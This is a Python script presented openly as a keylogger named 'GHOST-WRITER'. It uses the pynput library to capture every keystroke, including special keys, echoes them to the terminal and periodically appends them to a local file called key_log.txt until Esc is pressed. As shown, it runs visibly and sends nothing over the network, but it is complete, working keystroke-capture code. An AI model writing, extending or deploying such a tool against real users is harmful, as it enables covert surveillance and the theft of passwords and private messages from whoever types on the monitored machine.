from pynput import keyboard
import time
import os

# Define the log file and a buffer to hold keystrokes
log_file = "key_log.txt"
log_buffer = []
buffer_size = 50  # Write to file every 50 characters
last_write_time = time.time()
write_interval = 10 # Write to file every 10 seconds

def write_to_file():
    """Writes the content of the buffer to the log file."""
    global log_buffer
    global last_write_time
    
    if not log_buffer:
        return
        
    try:
        # Open in append mode and write the buffered content
        with open(log_file, "a", encoding="utf-8") as f:
            f.write("".join(log_buffer))
        
        # Clear the buffer after writing
        log_buffer = []
        last_write_time = time.time()
        print("\n[Log written to file]", end='', flush=True)
        
    except Exception as e:
        print(f"\n[Error writing to file: {e}]")

def on_press(key):
    """Handles key press events."""
    global log_buffer
    global last_write_time
    
    try:
        # Get the character of the pressed key
        char = key.char
        if char:
            # Append the character to the buffer
            log_buffer.append(char)
            print(char, end='', flush=True)
            
    except AttributeError:
        # Handle special keys
        key_name = str(key).replace("Key.", "").upper()
        
        if key == keyboard.Key.backspace:
            # Handle backspace by deleting the last character from the buffer and file
            if log_buffer:
                log_buffer.pop()
                print("\b \b", end='', flush=True) # Clear last character from terminal
        elif key == keyboard.Key.space:
            log_buffer.append(" ")
            print(" ", end='', flush=True)
        elif key == keyboard.Key.enter:
            log_buffer.append("\n")
            print("\n", end='', flush=True)
        elif key_name == "ESC":
            # Don't log the Esc key itself
            return
        else:
            # For other special keys, log their names in brackets for readability
            log_buffer.append(f"[{key_name}]")
            print(f"[{key_name}]", end='', flush=True)

    # Check if the buffer is full or if enough time has passed
    if len(log_buffer) >= buffer_size or (time.time() - last_write_time) >= write_interval:
        write_to_file()

def on_release(key):
    """Handles key release events."""
    # Stop the listener if the 'esc' key is pressed
    if key == keyboard.Key.esc:
        print("\nStopping keylogger...")
        write_to_file() # Write any remaining content before exiting
        return False

# Start the listener and join the thread
with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
    print("--------------------------------------------")
    print("--------------------------------------------")
    print("Welcome to GHOST-WRITER : The Ultimate Keylogger!!")
    print("--------------------------------------------")
    print("--------------------------------------------")
    print("--------------------------------------------")
    print("Keylogger started. Press 'Esc' to stop.")
    print("--------------------------------------------")
    listener.join()
